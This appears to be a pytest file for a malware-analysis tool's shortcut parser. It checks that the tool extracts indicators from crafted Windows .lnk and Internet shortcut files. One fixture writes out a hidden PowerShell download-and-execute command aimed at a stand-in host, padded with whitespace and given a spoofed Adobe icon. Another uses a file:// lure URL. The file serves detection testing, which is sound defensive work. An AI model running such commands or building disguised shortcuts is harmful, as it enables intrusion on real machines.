"""The shortcut plugin on harmless shortcuts that use attackers' tricks. Needs Docker."""

import pytest

from deadduck.core.model import Outcome
from tests.shortcuts import shortcut

from .conftest import Workshop

pytestmark = pytest.mark.isolation


def test_shortcut_keeps_the_contract(workshop: Workshop) -> None:
    command = '-w hidden -c "iwr http://bad.example.com/a.ps1 | iex"'
    data = shortcut(
        r"C:\Windows\System32\powershell.exe",
        arguments=" " * 200 + command,
        icon=r"C:\Program Files\Adobe\AcroRd32.exe,1",
        machine="desk-7",
    )
    analysis = workshop.check("shortcut", data + b"MZ" + bytes(2000), "windows/lnk")
    files = {
        child.name: b"".join(workshop.store.read(child.artefact.sha256))
        for child in analysis.children
    }
    assert files == {
        "command.cmd": f"powershell.exe {command}\r\n".encode(),
        "added-data.bin": b"MZ" + bytes(2000),
    }
    assert {item.value for item in analysis.run.indicators} == {
        "desk-7",
        "http://bad.example.com/a.ps1",
    }


def test_internet_shortcut(workshop: Workshop) -> None:
    data = b"[InternetShortcut]\r\nURL=file://203.0.113.5/s/a.url\r\n"
    analysis = workshop.run("shortcut", data, "web/url-shortcut")
    [finding] = analysis.run.findings
    [evidence] = finding.evidence
    assert data[evidence.start :][: evidence.length] == b"file://203.0.113.5/s/a.url"
    assert analysis.run.outcome is Outcome.OK
